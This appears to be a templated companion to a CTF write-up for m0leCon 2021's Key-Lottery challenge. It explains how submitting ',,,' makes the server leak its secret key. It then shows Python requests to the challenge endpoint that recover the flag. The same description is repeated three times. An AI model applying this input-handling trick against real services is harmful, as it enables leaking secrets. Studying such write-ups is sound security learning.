# Key-Lottery

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-61D487776089F7B8`
> Repository: C4T-BuT-S4D/m0leCon-2021-writeups
> Original path: misc/Key-Lottery/README.md
> Source: https://github.com/C4T-BuT-S4D/m0leCon-2021-writeups/blob/006d5729cbe09da71fe07346b7fcaa90d97010fd/misc/Key-Lottery/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

We are given a server that asks us to guess a random string of length 32. If we supply it a empty list that wouldn't throw an error during parsing before being converted to a set like ',,,', it will print us key_set, that wasn't reasigned to our list yet and containts the random string are were looking for.

## Concept

We are given a server that asks us to guess a random string of length 32. If we supply it a empty list that wouldn't throw an error during parsing before being converted to a set like ',,,', it will print us key_set, that wasn't reasigned to our list yet and containts the random string are were looking for.

## Objective

Reproduce the documented solution for Key-Lottery and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Tools

python

## Phases

### analysis: Writeup

We are given a server that asks us to guess a random string of length 32. If we supply it a empty list that wouldn't throw an error during parsing before being converted to a set like ',,,', it will print us key_set, that wasn't reasigned to our list yet and containts the random string are were looking for.

**Expected:** In [1]: import requests

In [2]: print(requests.post("http://key-lottery.challs.m0lecon.it/guess", data={"keys" : ",,,"}).text)
got empty key set: {'p1c4XEM2yDQwzCjtYco2tj6toB1A2KXT'}

In [3]: print(requests.post("http://key-lottery.challs.m0lecon.it/guess", data={"keys" : "p1c4XEM2yDQwzCjtYco2tj6toB1A2KXT"}).text)
{"p1c4XEM2yDQwzCjtYco2tj6toB1A2KXT":"<REDACTED_FLAG>"}

## Source

- Repository: `C4T-BuT-S4D/m0leCon-2021-writeups`
- Path: `misc/Key-Lottery/README.md`
- Commit: `006d5729cbe09da71fe07346b7fcaa90d97010fd`
- URL: https://github.com/C4T-BuT-S4D/m0leCon-2021-writeups/blob/006d5729cbe09da71fe07346b7fcaa90d97010fd/misc/Key-Lottery/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
